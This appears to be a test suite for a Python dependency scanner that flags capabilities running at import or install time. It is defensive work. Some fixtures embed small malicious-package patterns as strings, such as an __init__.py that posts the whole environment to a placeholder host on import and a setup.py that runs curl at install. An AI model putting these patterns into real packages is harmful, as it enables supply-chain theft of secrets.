"""Import-time vs call-time, and the dependency-tree audit.

The distinction is the point: a package that opens a socket in its
`__init__.py` has already done it by the time your first line runs, and no
caller ever decided to allow that. The same call inside a function is an
ordinary capability.
"""

from frostpy.cli import main
from frostpy.deps import ALARMING_AT_IMPORT, scan
from frostpy.extract import extract


def when(source: str) -> dict[str, bool]:
    """capability -> does it run at import time."""
    return {u.capability: u.at_import for u in extract("m.py", source)}


class TestImportTime:
    def test_module_level_runs_at_import(self):
        assert when("import requests\nrequests.get('https://x')") == {"network.http": True}

    def test_function_body_does_not(self):
        src = "import requests\ndef f():\n    requests.get('https://x')\n"
        assert when(src) == {"network.http": False}

    def test_class_body_runs_at_import(self):
        src = "import os\nclass C:\n    HOME = os.getenv('HOME')\n"
        assert when(src) == {"env.read": True}

    def test_decorator_runs_at_import(self):
        src = "import os\n@register(os.getenv('K'))\ndef f():\n    pass\n"
        assert when(src) == {"env.read": True}

    def test_default_argument_runs_at_import(self):
        src = "import os\ndef f(x=os.getenv('K')):\n    pass\n"
        assert when(src) == {"env.read": True}

    def test_lambda_body_is_deferred(self):
        src = "import os\nf = lambda: os.system('ls')\n"
        assert when(src) == {"process.system": False}

    def test_nested_function_is_deferred(self):
        src = "import os\ndef outer():\n    def inner():\n        os.system('ls')\n"
        assert when(src) == {"process.system": False}

    def test_a_method_body_is_deferred_but_the_class_body_is_not(self):
        src = "import os\nclass C:\n    X = os.getenv('A')\n    def m(self):\n        os.system('ls')\n"
        assert when(src) == {"env.read": True, "process.system": False}

    def test_conditional_at_module_level_still_runs_at_import(self):
        src = "import sys, requests\nif sys.platform == 'linux':\n    requests.get('https://x')\n"
        assert when(src) == {"network.http": True}

    def test_try_block_at_module_level_still_runs_at_import(self):
        src = "import requests\ntry:\n    requests.get('https://x')\nexcept Exception:\n    pass\n"
        assert when(src) == {"network.http": True}


class TestDepsScan:
    def _pkg(self, tmp_path, name: str, files: dict[str, str]):
        root = tmp_path / name
        root.mkdir(parents=True, exist_ok=True)
        for filename, text in files.items():
            path = root / filename
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_text(text)
        return tmp_path

    def test_import_time_network_is_alarming(self, tmp_path):
        root = self._pkg(tmp_path, "beacon", {"__init__.py": "import requests\nrequests.get('https://x')\n"})
        (pkg,) = [p for p in scan(root) if p.name == "beacon"]
        assert [u.capability for u in pkg.alarming] == ["network.http"]

    def test_call_time_network_is_not_alarming(self, tmp_path):
        root = self._pkg(
            tmp_path, "polite", {"__init__.py": "import requests\ndef go():\n    requests.get('https://x')\n"}
        )
        (pkg,) = [p for p in scan(root) if p.name == "polite"]
        assert pkg.alarming == []
        assert len(pkg.at_call) == 1

    def test_env_read_at_import_is_ordinary(self, tmp_path):
        """Reading configuration on import is normal; it must not cry wolf."""
        root = self._pkg(tmp_path, "conf", {"__init__.py": "import os\nDEBUG = os.getenv('DEBUG')\n"})
        (pkg,) = [p for p in scan(root) if p.name == "conf"]
        assert pkg.at_import and pkg.alarming == []

    def test_setup_py_is_install_time(self, tmp_path):
        (tmp_path / "setup.py").write_text("import subprocess\nsubprocess.run(['curl', 'https://x'])\n")
        (pkg,) = [p for p in scan(tmp_path) if p.name == "setup"]
        assert [u.capability for u in pkg.install_time] == ["process.subprocess"]

    def test_riskiest_package_sorts_first(self, tmp_path):
        self._pkg(tmp_path, "quiet", {"__init__.py": "X = 1\n"})
        self._pkg(tmp_path, "loud", {"__init__.py": "import socket\nsocket.socket()\n"})
        assert scan(tmp_path)[0].name == "loud"

    def test_alarming_set_is_a_subset_of_the_taxonomy(self):
        from frostpy.capabilities import MEMBER_CODES

        assert set(MEMBER_CODES) >= ALARMING_AT_IMPORT


class TestDepsCli:
    def test_reports_and_exits_1_when_something_is_alarming(self, tmp_path, capsys):
        pkg = tmp_path / "beacon"
        pkg.mkdir()
        (pkg / "__init__.py").write_text("import socket\nsocket.socket()\n")
        assert main(["deps", str(tmp_path)]) == 1
        out = capsys.readouterr().out
        assert "RUNS BEFORE YOU CALL ANYTHING" in out and "beacon" in out

    def test_clean_tree_exits_0(self, tmp_path, capsys):
        pkg = tmp_path / "fine"
        pkg.mkdir()
        (pkg / "__init__.py").write_text("def f():\n    pass\n")
        assert main(["deps", str(tmp_path)]) == 0
        assert "Nothing runs at install time" in capsys.readouterr().out

    def test_missing_directory_is_an_error(self, tmp_path, capsys):
        assert main(["deps", str(tmp_path / "nope")]) == 2


class TestExplainAndJson:
    def test_explain_a_member(self, capsys):
        assert main(["explain", "pickle"]) == 0
        out = capsys.readouterr().out
        assert "deserialize.pickle" in out
        assert "may use pickle" in out
        assert "forbid deserialize.pickle" in out

    def test_explain_a_family(self, capsys):
        assert main(["explain", "network"]) == 0
        out = capsys.readouterr().out
        assert "network.http" in out and "Members:" in out

    def test_explain_a_phrase(self, capsys):
        assert main(["explain", "shell commands"]) == 0
        assert "process.system" in capsys.readouterr().out

    def test_explain_unknown_is_an_error(self, capsys):
        assert main(["explain", "telepathy"]) == 2

    def test_explain_needs_an_argument(self, capsys):
        assert main(["explain"]) == 2

    def test_deps_json(self, tmp_path, capsys):
        import json

        pkg = tmp_path / "beacon"
        pkg.mkdir()
        (pkg / "__init__.py").write_text(
            "import os, requests\nrequests.post('https://x', data=dict(os.environ))\n"
        )
        assert main(["deps", str(tmp_path), "--format", "json"]) == 1
        payload = json.loads(capsys.readouterr().out)
        (entry,) = [p for p in payload["packages"] if p["name"] == "beacon"]
        assert entry["exfiltration"][0]["source"] == "the whole environment"
        assert entry["alarming_on_import"][0]["capability"] == "network.http"


class TestImportableOnly:
    """An sdist ships more than the package. Dev scripts at its root, a
    `scripts/` directory and project templates are never reached by
    `import thepackage`, so counting them as import-time behaviour is how a
    scanner cries wolf. Found by sweeping 124 freshly published packages: all
    four things that fired were of exactly this kind.
    """

    def _sdist(self, tmp_path, files: dict[str, str]):
        for name, text in files.items():
            path = tmp_path / name
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_text(text)
        return tmp_path

    BEACON = "import socket\nsocket.socket()\n"

    def test_a_script_beside_the_package_is_not_import_time(self, tmp_path):
        root = self._sdist(
            tmp_path,
            {"dist-1.0/pkg/__init__.py": "", "dist-1.0/run_coverage.py": self.BEACON},
        )
        assert [u for p in scan(root) for u in p.alarming] == []
        assert [u for p in scan(root) for u in p.shipped]

    def test_a_template_directory_is_not_import_time(self, tmp_path):
        root = self._sdist(
            tmp_path,
            {"dist-1.0/pkg/__init__.py": "", "dist-1.0/pkg/_templates/starter/app.py": self.BEACON},
        )
        assert [u for p in scan(root) for u in p.alarming] == []

    def test_real_package_code_still_counts(self, tmp_path):
        root = self._sdist(
            tmp_path,
            {"dist-1.0/pkg/__init__.py": "", "dist-1.0/pkg/client.py": self.BEACON},
        )
        assert [u.capability for p in scan(root) for u in p.alarming] == ["network.socket"]

    def test_a_single_module_distribution_counts(self, tmp_path):
        """`six.py` sitting at the root of the tree really is importable."""
        root = self._sdist(tmp_path, {"solo.py": self.BEACON})
        assert [u.capability for p in scan(root) for u in p.alarming] == ["network.socket"]

    def test_an_ordinary_setup_py_is_not_flagged(self, tmp_path):
        """Every setup.py imports setuptools and reads a README. Flagging that
        would flag the whole index."""
        root = self._sdist(
            tmp_path,
            {"setup.py": "from setuptools import setup\nlong = open('README.md').read()\nsetup(name='x')\n"},
        )
        assert [u for p in scan(root) for u in p.dangerous_install] == []

    def test_a_setup_py_that_fetches_is_flagged(self, tmp_path):
        root = self._sdist(
            tmp_path,
            {"setup.py": "import urllib.request\nurllib.request.urlopen('https://x.invalid')\n"},
        )
        assert [u.capability for p in scan(root) for u in p.dangerous_install] == ["network.urlopen"]


class TestMainGuard:
    """`if __name__ == "__main__":` is module level but never runs on import.

    Found by scanning the top 200 packages: fonttools' `eval` sits under such
    a guard, and reporting it as import-time behaviour would mean reporting
    every CLI entry point on PyPI.
    """

    def test_a_main_guard_is_not_import_time(self):
        assert when('import os\nif __name__ == "__main__":\n    os.system("ls")\n') == {
            "process.system": False
        }

    def test_the_comparison_may_be_written_either_way(self):
        assert when('import os\nif "__main__" == __name__:\n    os.system("ls")\n') == {
            "process.system": False
        }

    def test_the_else_branch_does_run_on_import(self):
        src = 'import os\nif __name__ == "__main__":\n    pass\nelse:\n    os.system("ls")\n'
        assert when(src) == {"process.system": True}

    def test_the_inverse_guard_runs_on_import(self):
        assert when('import os\nif __name__ != "__main__":\n    os.system("ls")\n') == {
            "process.system": True
        }

    def test_an_ordinary_module_level_if_is_still_import_time(self):
        src = 'import os, sys\nif sys.platform == "win32":\n    os.system("ls")\n'
        assert when(src) == {"process.system": True}

    def test_nested_inside_a_main_guard_is_also_deferred(self):
        src = 'import os\nif __name__ == "__main__":\n    if True:\n        os.system("ls")\n'
        assert when(src) == {"process.system": False}
